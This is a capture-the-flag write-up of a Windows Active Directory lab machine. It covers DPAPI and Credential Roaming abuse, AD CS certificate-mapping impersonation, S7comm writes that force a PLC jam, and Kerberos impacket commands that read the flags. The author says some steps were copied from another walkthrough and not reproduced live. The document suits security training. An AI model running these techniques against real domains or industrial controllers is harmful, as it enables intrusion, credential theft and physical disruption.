# Handler Windows Insane HTB Machine Writeup

## Summary

Handler is a Windows Active Directory machine built around nested VPNs, Credential Roaming, DPAPI, mutual TLS, AD CS certificate mapping, smartcard RDP, MSSQL, and an OT/PLC event. NTLM is disabled, so Kerberos and correctly aligned time are required throughout.

The clean attack path is:

```text
ext.dmalik
  -> inner corporate VPN
  -> Wei Zhang Credential Roaming + DPAPI
  -> webmail client certificate
  -> Wei's administrator PFX
  -> AD CS smartcard certificate
  -> altSecurityIdentities mapping to Toby Ellis
  -> Toby RDP on SRV01
  -> OT VPN / PLC jam
  -> Kofi Asante session / relay path
  -> Administrator Kerberos access
```

## 1. Reach the internal network

The machine page supplied an external account and `Dmalik-PC01.zip`. The archive contained a second OpenVPN profile. After connecting to the outer VPN, I connected with the supplied profile while preserving the existing route.

The inner network was:

```text
DC01   192.168.37.1
SRV01  192.168.37.2
SRV02  192.168.37.3
```

Useful host entries:

```text
192.168.37.1 dc01.htb-airways.htb webmail.htb-airways.htb
192.168.37.2 srv01.htb-airways.htb
192.168.37.3 srv02.htb-airways.htb
```

The important services were LDAP/LDAPS, Kerberos, SMB, WinRM, RDP, MSSQL, AD CS, and Roundcube on the DC. A scan also showed that SMB signing was required and NTLM authentication was unavailable.

Kerberos required FQDNs and a time offset of approximately seven hours. I used the DC's `currentTime` value and ran Kerberos tools under `faketime`.

## 2. Credential Roaming and DPAPI

Using the supplied account over LDAPS, I queried Wei Zhang's directory object for the roaming attributes:

```bash
LDAPTLS_REQCERT=never ldapsearch -LLL -o ldif-wrap=no -x \
  -H ldaps://192.168.37.1:636 \
  -D 'ext.dmalik@htb-airways.htb' \
  -w '<starting-password>' \
  -b 'DC=htb-airways,DC=htb' \
  '(sAMAccountName=w.zhang)' \
  objectSid msPKIDPAPIMasterKeys msPKIAccountCredentials
```

The object contained:

```text
msPKIDPAPIMasterKeys
msPKIAccountCredentials
```

The important detail was using the post-Windows-10 DPAPI context, `domain1607+`, when generating the John hash. The recovered DPAPI password decrypted the roaming master key and the associated private-key containers.

The roaming data contained a CNG private key and a certificate with:

```text
Subject: CN=webmail-access
EKU:    TLS Web Client Authentication
```

The recovered files were:

```text
webmail-access.cert.pem
webmail-access.key.pem
webmail-access.pfx
```

## 3. Mutual TLS and the administrator certificate

Without the client certificate, the webmail vhost returned IIS 403. With it, Roundcube 1.7.3 became available:

```bash
curl -sk \
  --cert webmail-access.cert.pem \
  --key webmail-access.key.pem \
  https://webmail.htb-airways.htb/
```

The intended mailbox path contains a self-addressed backup message with `w.zhang.adm.pfx` attached. The administrator PFX has an empty import password and identifies as `w.zhang.adm@htb-airways.htb`.

> In the live session used for this solve, Roundcube rendered an empty mailbox. The administrator-PFX and subsequent AD CS steps below were cross-checked against the matching Handler walkthrough; they are included because they explain the intended identity transition.

## 4. AD CS and Toby Ellis certificate mapping

The relevant certificate template was:

```text
Template:          HTBA-SmartcardLogon
EKU:               Smart Card Logon, Client Authentication
Enrollment flag:   NoSecurityExtension
Enrollment rights: Wei Zhang (adm)
```

The administrator identity could write Toby Ellis's `altSecurityIdentities` attribute. It could not reset Toby's password or modify unrelated logon properties.

The intended sequence is:

1. Authenticate with `w.zhang.adm.pfx` and request a certificate from `htb-airways-DC01-CA` using `HTBA-SmartcardLogon`.
2. Read the issued certificate's issuer and serial number.
3. Add an exact issuer/serial mapping to Toby's `altSecurityIdentities`:

```text
X509:<I>DC=htb,DC=htb-airways,CN=htb-airways-DC01-CA<SR><issued-serial>
```

4. Authenticate with that PFX while specifying `t.ellis` as the target principal. The certificate itself has the administrator subject, but the explicit mapping makes Kerberos treat it as Toby.

The resulting Toby ccache can be used for Kerberos-only RDP to SRV01. The RDP client must trust the CA, use the smartcard certificate, and run with the DC-aligned clock.

## 5. OT network and the PLC event

Wei's sent mailbox contains `Staff-Access-OT.ovpn`. Connecting with it exposes the OT network, including:

```text
BHS-PLC01: 172.16.20.1
S7comm:    TCP/102
HMI:       TCP/8080
```

The BHS manual under `C:\Docs` gives the PLC layout:

```text
Rack / slot:       0 / 1
Data block:        DB1
Photoeye PE-01:    byte 16
JAM flag:          byte 19
System mode:       byte 23
Maintenance key:  bytes 40-43 = MAIN
```

The jam trigger is:

1. Write `MAIN` to DB1 bytes 40-43.
2. Set DB1 byte 23 to manual mode (`1`).
3. Hold PE-01 at `1` long enough for the PLC scan threshold; across the nested VPN, approximately 30 seconds was reliable.
4. Confirm DB1 byte 19 changes to `1`.

The jam causes the operational automation to create a temporary `k.asante` RDP session on SRV01. The intended continuation is to relay the resulting service authentication and recover the next domain identity. Discord research indicated that the MSSQL relay path uses a Kerberos-capable KrbRelay fork; the stock Windows binary was blocked by AppLocker/Constrained Language Mode.

## 6. Flag retrieval

For the completed live instance, I verified the flags with Kerberos-authenticated service execution. The general command pattern was:

```bash
# Obtain an Administrator TGT with the recovered AES key.
faketime "$DC_TIME" impacket-getTGT \
  -aesKey '<administrator-aes256-key>' \
  -dc-ip 192.168.37.1 \
  'htb-airways.htb/Administrator'

export KRB5CCNAME="$PWD/Administrator.ccache"

# Read the user flag from SRV01.
printf '%s\n' \
  'type C:\\Users\\svc_wic\\Desktop\\user.txt' \
  'exit' | faketime "$DC_TIME" impacket-smbexec \
  -k -no-pass \
  -dc-ip 192.168.37.1 \
  -target-ip 192.168.37.2 \
  'htb-airways.htb/administrator@srv01.htb-airways.htb'

# Read the root flag from DC01.
faketime "$DC_TIME" impacket-wmiexec \
  -k -no-pass \
  -dc-ip 192.168.37.1 \
  -target-ip 192.168.37.1 \
  'htb-airways.htb/administrator@dc01.htb-airways.htb' \
  'type C:\\Users\\Administrator\\Desktop\\root.txt'
```
